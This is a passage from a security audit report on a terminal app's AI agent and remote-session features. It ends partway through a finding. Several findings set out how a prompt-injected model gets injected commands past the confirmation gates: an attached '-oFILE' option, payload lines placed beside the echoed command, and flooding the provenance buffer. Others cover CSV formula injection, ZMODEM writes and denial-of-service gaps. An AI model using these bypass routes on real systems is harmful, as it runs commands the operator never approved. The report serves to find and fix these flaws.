#### X-78a7338e29 Attached short write options are not recognised by the read-only allowlist, so `sort -oFILE` grades read

- **等级**：中（`medium`） · **置信**：high · **类别**：`approval-bypass` · **来源步骤**：cross-unit pass
- **位置**：`frontend/src/services/agent.ts:571`
- **二次核查**：已确认 · 证据 frontend/src/services/agent.ts:579-580 (with READ_UNSAFE_OPTIONS at :564-570 and the read pass-through at :539-544)
- **攻击者**：P3, the AI provider or a prompt-injected model, choosing the command argument.
- **到达路径**：command "sort -o<path> input" -> classifySegment (agent.ts:482) -> head `sort` is read-only -> hasUnsafeReadOption (agent.ts:571) truncates the option only at '=' and compares the whole token, so '-o<path>' never equals '-o' -> grade read -> shouldConfirm false in confirm_write (agent.ts:650) -> command written to the PTY.
- **缺失的控制**：Prefix matching for short options with an attached value (and for `--output=VALUE` on heads that take one), instead of exact token equality.
- **影响**：A command graded read can write or truncate an operator file the deny-list exists to protect, with no dialog in the default mode.
- **前置条件**：Default policy confirm_write (not confirm_all/bypass), an AI panel bound to a live session, and the model (hostile, compromised or prompt-injected) choosing the argument; no operator interaction is needed beyond having the agent running.
- **影响面**：other-users
- **修复方向**：In hasUnsafeReadOption, treat a token starting with a listed short option as a match (for example `lw.startsWith(opt) && opt.length === 2`), and add the same rule to readUnsafeOptions in backend/ai/mcp/risk.go.
- **核查理由**：hasUnsafeReadOption splits an option only at '=' and then requires exact equality with '-o'/'--output', so the attached form '-oFILE' is never recognised; `sort` stays on the read allowlist, classifySegment keeps the read grade and shouldConfirm returns false in confirm_write, and the command is typed into the PTY. The same gap exists in the mirrored backend/mcp risk.go hasUnsafeReadOption.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="x-a610341e66"></a>
#### X-a610341e66 capture_terminal tail_lines has no maximum and becomes a Go slice capacity, so one model-chosen integer kills the backend

- **等级**：中（`medium`） · **置信**：medium · **类别**：`missing-input-bound` · **来源步骤**：entry-point pass
- **位置**：`frontend/src/services/agent.ts:1591`
- **二次核查**：已确认 · 证据 backend/ai/mcp/job.go:1312-1317 (make with the caller's n); backend/ai/mcp/../app_mcp.go:1414-1416 (default only for <= 0); frontend/src/services/agent.ts:1590-1592 and agent.ts:671-678 (no upper boun
- **攻击者**：The AI model (threat-model principal P3), reached by prompt injection in remote terminal output, a skill body, an MCP tool result or model output, chooses the tool argument tail_lines. No dialog stands between the model and this call, because read-class tools never consult the confirmation policy.
- **到达路径**：tu.input.tail_lines -> nonNegativeLines (agent.ts:671, accepts any Number.isSafeInteger >= 0, no upper limit; called at agent.ts:1591) -> captureTerminal(tailLines) (terminalAgent.ts:274-277) -> CaptureScreen binding, which defaults the value only when it is <= 0 (app_mcp.go:1414) -> Screen.Tail(n) (backend/ai/mcp/job.go:1312) -> make([]string, 0, n) (job.go:1317). A value such as 1e15 makes cap*16 overflow the allocation size and panics 'makeslice: cap out of range'; a merely large value reserves cap*16 bytes up front, and a reservation past the address space ends in the Go runtime's unrecoverable 'out of memory'. Inferred step: the Wails binding dispatch performs no recover and neither app.go nor app_mcp.go installs one on this path, so the failure ends the backend process rather than the call.
- **缺失的控制**：An upper clamp on head_lines/tail_lines. Sibling actors bound their inputs — positiveMilliseconds, and truncateOutput (terminalAgent.ts:52) caps collect_output/execute_command output — and the backend defaults tailLines only for the <= 0 case (app_mcp.go:1414). Neither layer enforces a maximum, and captureTerminal itself applies no truncation at all.
- **影响**：One tool call with one integer terminates the local backend process: every live SSH/serial/database/container session, in-flight transfer, recorder and pending approval in that process is lost (asset A8), and the operator's AI panel is dead until restart. No data is read and no other principal is reached, which is why this stays medium.
- **前置条件**：The AI panel is in use against a session and the model-supplied tail_lines is a huge safe integer; the capture_terminal branch is dispatched with no shouldConfirm call, so no dialog intervenes.
- **影响面**：own
- **修复方向**：Clamp in one place the model cannot bypass: in nonNegativeLines (agent.ts:671) return Math.min(value, 5000), and re-check in CaptureScreen before Tail (`if tailLines > screen.Rows()*8 { tailLines = screen.Rows()*8 }`) so the binding is safe on its own.
- **核查理由**：nonNegativeLines accepts any Number.isSafeInteger >= 0, CaptureScreen defaults only when the value is <= 0, and Screen.Tail passes it straight to make([]string, 0, n) with no clamp, so the allocation size is model-controlled; the out-of-memory throw is fatal regardless of any recover in the binding dispatcher.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="x-00bff559c4"></a>
#### X-00bff559c4 Batch-result CSV export writes remote terminal output and error text into spreadsheet formula cells without neutralisation

- **等级**：中（`medium`） · **置信**：high · **类别**：`csv-formula-injection` · **来源步骤**：cross-unit pass
- **位置**：`frontend/src/services/batchExecute.ts:375`
- **二次核查**：已确认 · 证据 frontend/src/services/batchExecute.ts:370-390 (csvEscape at :381-389), reached from frontend/src/components/BatchExecuteDialog.vue:457-469
- **攻击者**：P1, a hostile or compromised remote host in the batch set, controlling the bytes its shell prints.
- **到达路径**：remote stdout chunk -> store.appendOutput (batchStore.ts:112, capped at 1e6 chars) -> exportCsv passes it through stripAnsi and csvEscape (batchExecute.ts:375) -> the operator saves the file through SaveFileDialogFiltered -> the cell beginning with '=' is evaluated when the .csv is opened in a spreadsheet.
- **缺失的控制**：Prefix neutralisation of cells starting with = + - @ TAB or CR; csvEscape only handles delimiters and quotes.
- **影响**：A remote host that the operator batch-connects to gets code execution in the operator's spreadsheet application (external data fetch or command execution depending on the program) as soon as the exported results are opened.
- **前置条件**：The operator batch-runs a command against the hostile host, then exports the results to CSV and opens that file in a spreadsheet that evaluates formulas (modern Excel prompts for DDE).
- **影响面**：other-users
- **修复方向**：In csvEscape (and the sibling writers at DBQueryEditor and netscan), prefix a cell that starts with = + - @ \t or \r with a single quote before quote-escaping.
- **核查理由**：exportCsv passes remote stdout and error text through stripAnsi and csvEscape only; csvEscape quotes delimiters/quotes/newlines and never neutralises a leading '=''+'/'-'/'@', and BatchExecuteDialog writes the string verbatim to the operator's chosen path. Remote output can start a cell with '=' simply by printing it first.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="x-0d2df18101"></a>
#### X-0d2df18101 Read-class command copied from untrusted output runs without confirmation when the output line also contains the just-run command

- **等级**：中（`medium`） · **置信**：high · **类别**：`missing-approval` · **来源步骤**：cross-unit pass
- **位置**：`frontend/src/services/localRisk.ts:297`
- **二次核查**：已确认 · 证据 frontend/src/services/localRisk.ts:297
- **攻击者**：P1/P3, a remote endpoint or model whose text reaches the agent as tool output, together with the injection it writes there
- **到达路径**：the agent runs a diagnostic through execute_command or capture_terminal -> noteObservedOutput records the output but skips any line that contains the command that produced it (localRisk.ts:294-300) -> the attacker prints its payload on a line that also contains that command, so the payload is never recorded -> the model proposes the payload -> commandEchoesObservedOutput returns false (localRisk.ts:308-312) -> getRisk grades it read -> shouldConfirm(risk, false) is false in confirm_write and confirm_dangerous (agent.ts:654-655) -> the payload runs with no dialog
- **缺失的控制**：The provenance check must not be silenced by text the attacker controls: excluding a line because it merely contains the operator's own command is a decision the attacker can arrange, and shouldConfirm then has no evidence to confirm on
- **影响**：A command injected into terminal, file or MCP output runs without the confirmation the confirm modes promise, so a hostile host or a prompt-injected model reaches command execution on the operator's machine or a saved connection (A5)
- **前置条件**：The default confirm_write (or confirm_dangerous) mode, the agent runs a command whose output the attacker controls, and the injection makes the model propose the payload.
- **影响面**：own
- **修复方向**：Only drop the exact echoed command line (normalized full-line equality, and only the leading echo of the command), never a line that merely contains it, so injected text keeps forcing the confirmation dialog
- **核查理由**：noteObservedOutput drops any line that merely contains the excluded command (localRisk.ts:297), a decision the attacker arranges because it knows the command it just executed, so shouldConfirm (agent.ts:646-656) at agent.ts:1472-1474 sees echoed=false and a 'read' grading executes the injected command without the confirmation that S6-I2 promises.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="x-ebe2f1e523"></a>
#### X-ebe2f1e523 Remote ZMODEM offer is written into the configured download directory with no operator approval

- **等级**：中（`medium`） · **置信**：high · **类别**：`unapproved-file-write` · **来源步骤**：cross-unit pass
- **位置**：`frontend/src/services/zmodemService.ts:521`
- **二次核查**：已确认 · 证据 frontend/src/services/zmodemService.ts:483, frontend/src/services/zmodemService.ts:521
- **攻击者**：P1, the SSH host the operator connected to; it controls every byte of terminal output
- **到达路径**：remote output -> backend/session/ssh_session.go:690 looksLikeZmodemHeader flips the session into binary mode and emitBinary hands the bytes to the renderer -> the ZMODEM detector is started for every SSH panel (frontend/src/components/BaseTerminal.vue:1651) -> the incoming offer is confirmed automatically (frontend/src/services/zmodemService.ts:483) -> handleReceive asks only for a directory, and returns settings.terminal.zmodemDownloadDir with no dialog when it is set (zmodemService.ts:521-524) -> receiveOffer writes the file and only prompts when the target already exists (zmodemService.ts:773-820)
- **缺失的控制**：An operator approval (or an operator-armed receive session) before the first offer of a remote-initiated ZMODEM session is accepted; the code asks only for a destination directory, and nothing asks whether the transfer may happen
- **影响**：A host the operator merely logs into, or any host that injects output into the session, can write files with attacker-chosen content and attacker-chosen (sanitized) names into the operator's download directory, giving a foothold that the operator may later execute
- **前置条件**：The operator connects to the hostile host and has settings.terminal.zmodemDownloadDir set (otherwise a directory dialog appears first); only the download directory is writable and names are reduced to one component.
- **影响面**：own
- **修复方向**：Treat a remote-initiated offer as an untrusted write: require an explicit confirmation per ZMODEM session (or require the operator to arm the receive with SessionStartZmodem) even when a default download directory is configured
- **核查理由**：The detector runs for every SSH panel and accepts the incoming session automatically (detection.confirm(), zmodemService.ts:483), the destination is taken from the configured download dir with no dialog (zmodemService.ts:519-524), and receiveOffer writes the file, prompting only when the target already exists — nothing asks whether the transfer may happen, and SECURITY.md documents no such trade-off.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="f-3f744f7fc6"></a>
#### F-3f744f7fc6 Read-class tools never consult the confirmation policy, so confirm_all does not gate terminal capture

- **等级**：低（`low`） · **置信**：medium · **类别**：`missing-approval-gate` · **来源步骤**：unit review
- **位置**：`frontend/src/services/agent.ts:1589`
- **二次核查**：已确认 · 证据 frontend/src/services/agent.ts:1589
- **攻击者**：P3 (AI provider, or a prompt-injected model driven by terminal output) returning a `capture_terminal`, `collect_output` or `read_skill_file` tool call.
- **到达路径**：tool_use `capture_terminal` reaches the branch at agent.ts:1589 with no call to shouldConfirm (agent.ts:650) on that branch -> captureTerminal (agent.ts:1594) -> terminalAgent.ts:274 CaptureScreen returns the screen -> the text becomes a tool message in the conversation and is sent to the model provider on the next request (agent.ts:1296). The sibling branches gate themselves: execute_command (agent.ts:1474), start_command (agent.ts:1544), literal send_terminal_key (agent.ts:1670) and external MCP tools (agent.ts:1895).
- **缺失的控制**：No branch of the read-class tools evaluates the operator's policy, so the confirm_all mode — documented as 'every command needs approval' (backend/ai/mcp/server.go:202) — never sees a screen read.
- **影响**：With confirm_all selected the operator sees no dialog when the whole terminal screen is shipped to the model provider, although a screen or output buffer may contain passwords the operator typed (A4/W3); the MCP server gates the identical capability for exactly this reason (backend/ai/mcp/tools_job.go:449-451).
- **前置条件**：The AI execution mode is confirm_all, and the focused session's screen holds something worth reading.
- **影响面**：own
- **修复方向**：Route capture_terminal, collect_output and read_skill_file through shouldConfirm('read') and setPendingCommand when it returns true, mirroring the RiskRead gate in backend/ai/mcp/tools_job.go:451.
- **核查理由**：The capture_terminal branch at :1589 never calls shouldConfirm (:650), while the MCP server gates the same capability with a RiskRead check (tools_job.go:447-451); the documented trade-off N1/SECURITY.md covers only the default policy and names confirm_all as the mitigation, which this path ignores.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="x-8a1601d2d8"></a>
#### X-8a1601d2d8 read_skill_file loads a disabled or non-model-invocable skill's files into the model context

- **等级**：低（`low`） · **置信**：high · **类别**：`disabled-state-not-enforced` · **来源步骤**：lifecycle pass
- **位置**：`frontend/src/services/agent.ts:1866`
- **二次核查**：已确认 · 证据 frontend/src/services/agent.ts:1866 (no skill-meta lookup); backend/store/skills_store.go:598-620 (no Enabled/ModelInvocable check); contrast frontend/src/services/agent.ts:1827-1828
- **攻击者**：P3: the AI model, including instructions injected into it from remote output. It controls the `name` and `path` arguments of a read_skill_file tool call.
- **到达路径**：model tool call read_skill_file (tool declared at frontend/src/services/llm.ts:507) -> validateReadSkillFileInput (agent.ts:796) -> GetSkillFile call with no skill-meta lookup (agent.ts:1866) -> app.GetSkillFile (app_ai.go:2491) -> SkillsStore.GetSkillFile resolves the directory from List() without reading Enabled or ModelInvocable (backend/store/skills_store.go:598-620) -> readCapped returns the file -> text is appended to the conversation as skill instructions (agent.ts:1870-1876)
- **缺失的控制**：The enabled / model-invocable gate that every other consumer applies: buildSkillIndex filters enabledSkills by modelInvocable (agent.ts:989) and the use_skill handler throws for a disabled or non-invocable skill (agent.ts:1827-1828). The read_skill_file handler has neither check, and the backend GetSkillFile has none either.
- **影响**：Skill text the operator switched off, or restricted to manual `/name` invocation, is still pulled into the model's context by name and treated as instructions for the current task. The disable decision (ends.1 of the family) does not stop the skill's runbook/scripts from guiding the agent, including after the operator disabled it precisely because its instructions were not trusted. Gains stay on the operator's own machine, hence low.
- **前置条件**：a skill exists that the operator disabled or made non-invocable, and the model calls read_skill_file with its name
- **影响面**：own
- **修复方向**：In the read_skill_file branch, resolve the skill meta first and throw when `!meta.enabled || !meta.modelInvocable`, exactly as use_skill does at agent.ts:1827-1828.
- **核查理由**：The read_skill_file handler and the backend GetSkillFile resolve only the skill directory from List() and check neither Enabled nor ModelInvocable, unlike use_skill; the text and its effect stay on the operator's own machine, so low.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="f-f98ec4cca5"></a>
#### F-f98ec4cca5 Batch execute waits for the shell with no deadline and ignores cancel, so one stalled host pins the run and leaks its session

- **等级**：低（`low`） · **置信**：high · **类别**：`missing-deadline` · **来源步骤**：unit review
- **位置**：`frontend/src/services/batchExecute.ts:228`
- **二次核查**：已确认 · 证据 frontend/src/services/batchExecute.ts:228
- **攻击者**：P1, the remote SSH endpoint of a host in the batch: it decides whether the connection ever reaches the connected state (accepting TCP and never completing authentication, or asking for an interactive password that no one answers). The operator's batch config allows timeout <= 0 (documented at store/batchStore.ts:52).
- **到达路径**：executeBatch passes config.timeout*1000, which is 0 when the operator set timeout <= 0 (batchExecute.ts:348, batchStore.ts:52) -> no timeoutHandle is armed (batchExecute.ts:131) -> run() reaches the wait-for-connected gate (batchExecute.ts:228-234), which resolves only on a session:status 'connected' (batchExecute.ts:161-170) -> the cancel poll is installed only after SessionWrite (batchExecute.ts:259-264), so isCancelled() is never read while the run waits -> settle/cleanup (batchExecute.ts:121-128, 103-115), the only path that calls CloseSession, never runs -> Promise.allSettled never resolves (batchExecute.ts:365) so batchStore.finishBatch is never called and the 150 ms flush interval and pendingOutputs stay alive (batchStore.ts:145-155)
- **缺失的控制**：A deadline (or a fixed connect cap independent of the operator's optional timeout) on the wait-for-connected gate, and an isCancelled() check that can break that wait and close the session.
- **影响**：A remote endpoint that stalls the handshake, or a host awaiting interactive auth, makes one entry of the batch hang forever: the backend session is never closed, a semaphore permit stays held, the session:data/session:status listeners stay registered, the store's flush timer keeps running, and the Cancel button has no effect on that host. Each attempt accumulates one more session in the backend and one more rendering timer in the renderer.
- **前置条件**：the operator sets the batch timeout to <= 0 (default is 30 s, batchStore.ts:52/60), and the endpoint completes authentication but withholds the channel-open/pty-req/shell reply.
- **影响面**：own
- **修复方向**：Arm the run's deadline even when the operator sets timeout <= 0 (a fixed connect cap), and start the cancel poll before the connected gate so the gate resolves on cancellation and settle() closes the session.
- **核查理由**：executeOnHost's wait-for-connected gate (batchExecute.ts:228) resolves only on a 'connected' or 'error' status and the cancel poll is installed only after SessionWrite (batchExecute.ts:260), so with config.timeout <= 0 (batchExecute.ts:348, batchExecute.ts:131) nothing settles the run, cleanup/CloseSession never runs and Promise.allSettled never resolves (batchExecute.ts:365); the finding's two named stalls (TCP/handshake stall, unanswered interactive password) are in fact bounded by the backend's 30 s handshake deadline (ssh_dial.go:28,69) and 120 s auth prompt (ssh_session.go), but the sessi
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="f-7875ad49c1"></a>
#### F-7875ad49c1 Provenance window exempts any output line that merely contains the command the agent just ran

- **等级**：低（`low`） · **置信**：high · **类别**：`confirmation-bypass` · **来源步骤**：unit review
- **位置**：`frontend/src/services/localRisk.ts:297`
- **二次核查**：已确认 · 证据 frontend/src/services/localRisk.ts:297
- **攻击者**：P1 hostile remote host or P4 hostile file content: it controls the text lines that come back as terminal output and is shown the exact command the agent typed (the PTY echo), so it can place that text inside its own output line.
- **到达路径**：attacker output line -> noteObservedOutput(result.output, command) at frontend/src/services/agent.ts:1516 -> localRisk.ts:297 skips every line for which `line.includes(excluded)` holds, so a payload printed on the same line as the echoed command is never recorded -> commandEchoesObservedOutput(command) at agent.ts:1472 returns false -> shouldConfirm() at agent.ts:654 (`case 'confirm_write': return echoed || risk !== 'read'`) does not force the dialog -> executeCommand types the command into the live terminal (frontend/src/services/terminalAgent.ts:171).
- **缺失的控制**：The exclusion is a substring test instead of an identity test: only a line that IS the echo of the executed command should be skipped, but any attacker line that merely mentions it is dropped from the untrusted-output buffer.
- **影响**：A command proposed by untrusted output is not marked as 'observed in untrusted output', so the extra confirmation that S6-I2 promises is not raised; whenever the local classifier grades the payload read (only heads on the read allowlist do, e.g. `cat`), the command runs and its output enters the model context and the transcript with no dialog.
- **前置条件**：execution mode confirm_write/confirm_dangerous (default confirm_write), the payload graded 'read' by the local classifier, and the model induced to run it.
- **影响面**：own
- **修复方向**：Skip a line only when its normalized form equals the excluded command (or equals prompt-prefix + command); keep recording any line that merely contains that text.
- **核查理由**：noteObservedOutput drops a line when `excluded && line.includes(excluded)` (an over-broad substring test on the command that produced the output) rather than only the line that is the echo, and shouldConfirm() then takes the `echoed || risk !== 'read'` branch with echoed=false, so the command is executed without the extra confirmation that S6-I2 promises.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="f-1f5a74ebc1"></a>
#### F-1f5a74ebc1 Untrusted-output buffer is a 64 KB FIFO that attacker output volume can flush

- **等级**：低（`low`） · **置信**：high · **类别**：`missing-limit` · **来源步骤**：unit review
- **位置**：`frontend/src/services/localRisk.ts:302`
- **二次核查**：已确认 · 证据 frontend/src/services/localRisk.ts:302
- **攻击者**：P1 hostile remote host or P4 hostile file: it decides how much output a command produces after the payload line.
- **到达路径**：payload line printed by the attacker -> noteObservedOutput records it (localRisk.ts:298) -> the same attacker then prints more than OBSERVED_OUTPUT_LIMIT (64 KB, localRisk.ts:260) of ordinary output -> the while loop at localRisk.ts:302-305 shifts the payload line out of observedOutputLines -> commandEchoesObservedOutput at agent.ts:1472 no longer matches -> shouldConfirm at agent.ts:654 does not add the dialog.
- **缺失的控制**：Eviction is by total bytes of attacker-controlled text, with no per-source or per-tool-result boundary and no protection for a line that was a candidate injection; the attacker's own volume decides what evidence survives.
- **影响**：The same confirmation bypass as above (a read-graded injected command runs with no dialog in confirm_write/confirm_dangerous) without needing the payload to share a line with the echo.
- **前置条件**：execution mode confirm_write/confirm_dangerous, payload graded 'read', and the payload is proposed by the model after the flood.
- **影响面**：own
- **修复方向**：Evict per tool result or per turn (drop the oldest tool result's lines as a unit) instead of by a global byte counter, so one result's volume cannot discard another result's lines.
- **核查理由**：the eviction loop removes the oldest normalized lines as soon as attacker-controlled bytes exceed OBSERVED_OUTPUT_LIMIT (64 KB, localRisk.ts:260/302-303), with no per-result boundary and no protection for a line that was the sole candidate injection, so commandEchoesObservedOutput() no longer finds it and shouldConfirm() (agent.ts:654) does not force the dialog.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="x-cb2c77f504"></a>
#### X-cb2c77f504 ConfigMap properties preview runs an unbounded quadratic unicode-escape regex over cluster-supplied values

- **等级**：低（`low`） · **置信**：medium · **类别**：`regex-backtracking-dos` · **来源步骤**：entry-point pass
- **位置**：`frontend/src/services/propertiesPreview.ts:6`
- **二次核查**：已确认 · 证据 frontend/src/services/propertiesPreview.ts:6; entry built at frontend/src/services/k8sResources.ts:94-105; called in the template at frontend/src/components/K8sDetailDrawer.vue:104 and :119
- **攻击者**：A hostile or compromised Kubernetes API server (threat-model principal P1) that serves a ConfigMap in a cluster the operator opened; the operator must expand the entry in the resource drawer.
- **到达路径**：cluster-supplied ConfigMap data value -> frontend/src/services/k8sResources.ts:94 keeps the value verbatim (no slice, no length check) -> :105 marks lang='conf' for any value matching /^\s*[\w.-]+\s*=/m -> frontend/src/components/K8sDetailDrawer.vue:99 and :119 call decodePropertiesUnicode(entry.value) inside the render function, so the scan repeats on every re-render -> frontend/src/services/propertiesPreview.ts:6 runs the global regex /(\\+)u([0-9a-fA-F]{4})/ at every start offset, and at each offset the greedy (\\+) consumes the remaining backslash run and then gives it back one character at a time because no 'u' follows (step inferred: the JavaScript engine's backtracking cost) -> total work is quadratic in the length of the backslash run -> the webview's renderer thread is blocked for that whole time.
- **缺失的控制**：No bound on the input before the decode and no linear-time scan. The sibling parse entry in the same drawer bounds its remote input at 2 MiB (K8sDetailDrawer.vue:588-589 with yamlParseMaxLen at :349), and the only peer in this group that is bounded, readAttachmentFile, gets its byte cap from validateAttachment (frontend/src/services/attachments.ts:166). A size bound alone is not sufficient here, because the cost is quadratic: a 100 KB run of backslashes already costs on the order of 5e9 match steps per render.
- **影响**：One expanded ConfigMap entry freezes the app's renderer for seconds to minutes per render, with no way to cancel short of killing the process; unsaved renderer state (open editor drafts, terminal views being rebuilt) is lost. It stays inside the operator's own desktop app and needs a hostile cluster plus an operator action, so the gain is availability only.
- **前置条件**：The operator opens the resource drawer and expands a ConfigMap entry whose value is detected as 'conf' and contains a long backslash run.
- **影响面**：own
- **修复方向**：Decode with a single linear pass instead of the backtracking regex (walk the string once with indexOf('\\u'), count the preceding run of backslashes, and copy the run without rescanning it), and skip the decode (fall back to the raw value) above a fixed bound such as 256 KiB, the same way yamlParseMaxLen guards load() at K8sDetailDrawer.vue:588.
- **核查理由**：decodePropertiesUnicode runs in the template for a 'conf' entry and its /(\\+)u([0-9a-fA-F]{4})/g backtracks over the whole backslash run at each start offset, while configMapEntries keeps the value verbatim with no length bound and the 2 MiB yamlParseMaxLen guard covers only the edit/save path.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="f-f8f8549a9f"></a>
#### F-f8f8549a9f Remote-triggered OSC 52 clipboard approval prompt has no rate limit and no de-duplication

- **等级**：低（`low`） · **置信**：medium · **类别**：`unbounded-approval-prompt` · **来源步骤**：unit review
- **位置**：`frontend/src/services/terminalManager.ts:406`
- **二次核查**：已确认 · 证据 frontend/src/services/terminalManager.ts:406
- **攻击者**：P1 remote endpoint: the SSH/telnet/serial peer (or anything in the terminal stream, e.g. tmux/vim over an ssh chain) controls the bytes of `session:data`, including the OSC 52 sequences it chooses to emit.
- **到达路径**：remote bytes -> `session:data` event -> xterm parser of the visible terminal -> ClipboardAddon `writeText` callback at frontend/src/services/terminalManager.ts:511-516 -> `handleOsc52ClipboardWrite` at frontend/src/services/terminalManager.ts:396 -> `ElMessageBox.confirm` at frontend/src/services/terminalManager.ts:406. One modal prompt per OSC 52 write, with no debounce, no per-session cap and no attempt window, so a loop of OSC 52 writes keeps an identical modal dialog on screen (the step where the addon invokes `writeText` once per sequence is the inferred one; node_modules is not present to read it).
- **缺失的控制**：A limit on how often a remote-driven approval prompt may be raised for a session (and a way for the operator to see which program/selection is writing). The sibling approval path for MCP tool calls is capped (threat-model S7 I6 `approvalRateMax` in backend/ai/mcp/server.go); this prompt path has no such bound.
- **影响**：A malicious remote can keep the operator in a stream of modal dialogs that block the terminal UI for as long as it keeps printing (A8), and every dialog is another chance to obtain the approval that writes attacker-chosen text into the local clipboard, ready for a later paste — exactly the F-12.5 threat the gate exists to prevent (W2).
- **前置条件**：terminal.osc52Clipboard stays at 'ask' (default), the session is attached, and the clipboard addon invokes writeText once per sequence (node_modules is absent, so that step rests on the addon's writeText contract, which the repository's own test mirrors)
- **影响面**：own
- **修复方向**：Coalesce OSC 52 writes per session and drop them after N prompts in a short window (reuse the shape of the MCP approval rate limit), and show the truncated text/selection in the dialog so the approval is informed.
- **核查理由**：handleOsc52ClipboardWrite awaits ElMessageBox.confirm on every call with no counter, while the sibling remote-driven approval path is capped (backend/ai/mcp/server.go approvalRateMax per the threat model), so the missing limit is real; the gain stays inside the operator's own session and clipboard, hence low.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="x-143644141d"></a>
#### X-143644141d openExternalUrl forwards any caller-supplied URI to the OS handler with no scheme allow-list

- **等级**：低（`low`） · **置信**：medium · **类别**：`url-scheme-validation` · **来源步骤**：cross-unit pass
- **位置**：`frontend/src/services/webSftpBridge.ts:294`
- **二次核查**：待定 · 证据 frontend/src/services/webSftpBridge.ts:294-300; frontend/src/utils/externalLinks.ts:21-36; frontend/src/components/BaseTerminal.vue:1588-1592
- **成立条件（conditional）**：The pinned @xterm/addon-web-links 0.12.0 hands a non-http(s) URI (an OSC 8 hyperlink or a custom matcher match) to the activate callback that forwards it to openExternalUrl.
- **攻击者**：The remote endpoint whose bytes are drawn in the terminal (SSH/telnet/serial/container shell), which chooses any URI it prints, and secondarily a release-metadata field.
- **到达路径**：remote bytes -> terminal -> the WebLinksAddon activate callback (frontend/src/composables/useTerminal.ts:607-609, frontend/src/components/BaseTerminal.vue:1588-1591) gated only on Ctrl/⌘-click -> openExternalUrl(uri) (frontend/src/services/webSftpBridge.ts:294) -> Browser.OpenURL(uri) at :299 (window.open at :296 also bypasses the anchor guard, which only re-checks calls made on the patched window.open).
- **缺失的控制**：The http(s)/mailto allow-list of decideLinkAction (frontend/src/utils/externalLinks.ts:21-34), which the sibling anchor and window.open sinks do apply (externalLinks.ts:62, :88), is not applied at this sink.
- **影响**：With one operator click a hostile host can hand an arbitrary scheme (file:, smb:, or a registered custom handler) to the OS instead of a web URL, reaching local handlers the app never intended to expose.
- **前置条件**：The pinned @xterm/addon-web-links must surface a non-http(s) URI to the activate callback (the app passes no urlRegex) and the operator must Ctrl+click the underlined text.
- **影响面**：own
- **修复方向**：Resolve the URI through decideLinkAction(url, location.origin) inside openExternalUrl and drop everything that is not an open-external result.
- **核查理由**：The missing allow-list at openExternalUrl is real (webSftpBridge.ts:294-299 calls Browser.OpenURL directly, unlike its sibling sinks), but whether a non-http URI can ever reach it is decided by the default matcher of @xterm/addon-web-links 0.12.0 — a dependency that is not vendored in this repository (only the xterm core and webgl tarballs are, frontend/vendor) — so that step cannot be read here; the app's own comment says the addon underlines http/https links only.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="f-597866ca1d"></a>
#### F-597866ca1d ZMODEM receive writes remote bytes with no cap on file size, session total, or number of files

- **等级**：低（`low`） · **置信**：high · **类别**：`unbounded-resource-consumption` · **来源步骤**：unit review
- **位置**：`frontend/src/services/zmodemService.ts:807`
- **二次核查**：已确认 · 证据 frontend/src/services/zmodemService.ts:800
- **攻击者**：P1, the SSH/Telnet host the operator is connected to: it chooses the ZMODEM offer headers and sends every byte of the following binary stream.
- **到达路径**：session:binary event (zmodemService.ts:581-586) -> Sentry.on_detect starts a receive session (481) -> handleReceive accepts every 'offer' it gets (734-752) -> receiveOffer reads the peer's declared size only for the progress entry (771, 785-788) while onInput forwards each received chunk to AppendFileBase64 without any bound (800-813) and offerCount has no ceiling (745).
- **缺失的控制**：There is no limit on bytes per file, bytes per session, or number of offers, and a sender that exceeds its declared details.size is not treated as a protocol violation.
- **影响**：A malicious or compromised host can fill the operator's disk (or the tenant's staging volume in the server build) and create an unlimited number of files in the download directory; with a default download directory configured, the whole stream lands without any prompt.
- **前置条件**：the operator is connected to the host; with a default download directory configured there is no dialog at all, otherwise one directory pick, and only the 20 s inactivity watchdog stands in the way (a continuously sending peer never trips it).
- **影响面**：own
- **修复方向**：Keep a cumulative byte counter and an offer counter per session in startZmodemService, abort through abortCtl.abort() once a per-file ceiling, a session-total ceiling or a file-count ceiling is crossed, and fail the transfer when the sender passes its declared size.
- **核查理由**：receiveOffer reads details.size only for the progress entry (zmodemService.ts:771) and forwards every chunk to AppendFileBase64 without any limit (zmodemService.ts:800-816), while handleReceive accepts each offer with an unbounded counter (zmodemService.ts:745); the only timeout is the idle watchdog, which a greedy sender never triggers.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="x-48e6d79c76"></a>
#### X-48e6d79c76 ZMODEM offer filename reaches the overwrite confirmation and the download target with control characters and bidi overrides intact

- **等级**：低（`low`） · **置信**：medium · **类别**：`unicode-spoofing` · **来源步骤**：entry-point pass
- **位置**：`frontend/src/services/zmodemService.ts:955`
- **二次核查**：已确认 · 证据 frontend/src/services/zmodemService.ts:954-965 (sanitizer), :776 (prompt text) and :773 (final save path)
- **攻击者**：The operator of a remote host the user connected to (SSH/LAN peer, threat-model P1), who controls the ZMODEM offer bytes written into the session stream.
